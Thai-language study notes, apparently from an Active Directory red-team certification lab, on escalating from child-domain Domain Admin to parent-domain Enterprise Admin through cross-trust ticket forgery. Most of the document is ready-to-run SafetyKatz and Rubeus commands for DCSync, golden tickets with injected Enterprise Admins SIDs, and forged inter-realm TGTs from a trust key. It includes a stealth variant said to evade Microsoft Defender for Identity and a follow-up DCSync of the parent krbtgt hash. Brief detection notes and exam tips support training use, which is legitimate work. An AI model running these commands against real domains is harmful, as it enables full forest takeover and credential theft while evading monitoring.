ท่า krbtgt เอาตั๋วไปยื่นให้โดเมนตัวเองออก inter realm TGT ให้ 
ส่วนท่า trust key คือเอา trust key มาปลอม inter realm TGT เองแล้วเอาไปยื่นโดเมนที่อยากไป

### 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- Domain Privilege Escalation → Cross Trust Attacks
- เริ่มจาก DA ใน Child Domain → ยกระดับขึ้นเป็น EA ใน Parent Domain

---

### 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- สิทธิ์ที่ต้องมี: Domain Admin (DA) ใน dollarcorp.moneycorp.local
- เครื่องมือที่ต้องมี: SafetyKatz, Rubeus
- ข้อมูลที่ต้องรู้ล่วงหน้า:
    - SID ของ dollarcorp (child domain)
    - SID ของ moneycorp + 519 (Enterprise Admins group)
    - krbtgt hash **หรือ** Trust Key (ได้จาก DCSync ทั้งคู่)

---

### ⚔️ คำสั่งโจมตี (Attack Command)

**วิธีที่ 1: krbtgt Hash — หลอก dollarcorp KDC ให้ออก inter-realm TGT จริงๆ**

###  **Step 1**
- ทำ [[DCSync]] ก่อน


**หา SID ของ domain ปัจจุบัน:**
```powershell
Get-DomainSID
```

**หา SID ของกลุ่ม Enterprise Admins (ต้องระบุ domain แม่):**
```powershell
Get-DomainGroupMember -Identity "Enterprise Admins" -Domain moneycorp.local
```


###  **Step 2**
```powershell
# Step 2 - Forge Golden Ticket + ยัด EA SID เข้าไป
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-golden /user:Administrator /id:500 /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-719815819-3726368948-3917688648 /sids:S-1-5-21-335606122-960912869-3279953914-519 /aes256:154cb6624b1d859f7080a6615adc488f09f92843879b3d914cbcb5a8c3cda848 /netbios:dcorp /createnetonly:C:\Windows\System32\cmd.exe /show /ptt

# Step 2 (Stealth) - ใช้ Rubeus แอบเป็น DC แทน หลบ MDI
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-golden aes256:154cb6624b1d859f7080a6615adc488f09f92843879b3d914cbcb5a8c3cda848 user:dcorp-dc$ id:1000 domain:dollarcorp.moneycorp.local sid:S-1-5-21-719815819-3726368948-3917688648 sids:S-1-5-21-335606122-960912869-3279953914-516,S-1-5-9 dc:DCORP-DC.dollarcorp.moneycorp.local ptt
```

---

**วิธีที่ 2: Trust Key — ข้าม dollarcorp KDC ปลอม inter-realm TGT เองเลย**

```powershell
# Step 1 - DCSync ดึง Trust Key (เก็บอยู่ใน mcorp$ account)
SafetyKatz.exe "lsadump::dcsync /user:dcorp\mcorp$" "exit"

# หรือดึงแบบนี้ก็ได้
SafetyKatz.exe "lsadump::trust /patch"

# Step 2 - Forge inter-realm TGT ด้วย Trust Key
Rubeus.exe silver 
  /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL
  /rc4:17e8f4d3f4b46e95048a66a5dd890ee3
  /sid:S-1-5-21-719815819-3726368948-3917688648
  /sids:S-1-5-21-335606122-960912869-3279953914-519
  /ldap
  /user:Administrator
  /nowrap

# Step 3 - เอาตั๋วไปยื่น moneycorp KDC โดยตรง
Rubeus.exe asktgs 
  /service:http/mcorp-dc.MONEYCORP.LOCAL
  /dc:mcorp-dc.MONEYCORP.LOCAL
  /ptt
  /ticket:<FORGED TICKET>
```

---

### ✅ ผลลัพธ์ที่ได้ (What You Get)

- สิทธิ์ Enterprise Admin บน moneycorp.local
- เข้าถึง mcorp-dc ได้โดยตรง
- DCSync จาก moneycorp ได้เลย ดึง krbtgt hash ของ parent domain มาได้

---

### ➡️ ขั้นต่อไป (Next Step / Attack Path)

- DCSync ดึง krbtgt hash ของ moneycorp เพื่อทำ Golden Ticket บน parent domain
- เข้าถึง eu-sql ผ่าน Database Links ข้าม forest ได้

```powershell
# DCSync จาก parent domain หลังได้ EA แล้ว
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-dcsync /user:mcorp\krbtgt /domain:moneycorp.local" "exit"
```

---

### 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- วิธีที่ 1 (krbtgt): มี traffic ผิดปกติบน dollarcorp DC — MDI อาจตรวจจับได้
- วิธีที่ 1 Stealth (dcorp-dc$): MDI เห็นเป็น DC คุยกับ DC ดูปกติกว่า
- วิธีที่ 2 (Trust Key): ไม่มี traffic บน dollarcorp DC เลย Stealthy กว่ามาก
- ทั้งคู่ทิ้งร่องรอยบน moneycorp KDC เมื่อมีการยื่นตั๋ว

---

### 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- SID + 519 คือ Enterprise Admins เสมอ, 516 คือ Domain Controllers, S-1-5-9 คือ Enterprise Domain Controllers
- ต้องเปลี่ยน krbtgt password **2 รอบ** ถึงจะ invalidate Golden Ticket ได้ เพราะมี password history
- Trust Key เก็บอยู่ใน machine account ชื่อ mcorp$ ไม่ใช่ใน LSASS อย่างเดียว ดึงผ่าน DCSync ได้เลย
- SID Filtering ต้องปิดอยู่ (ซึ่งเป็น default ใน intra-forest) ถ้าเปิดอยู่ท่านี้ใช้ไม่ได้เลย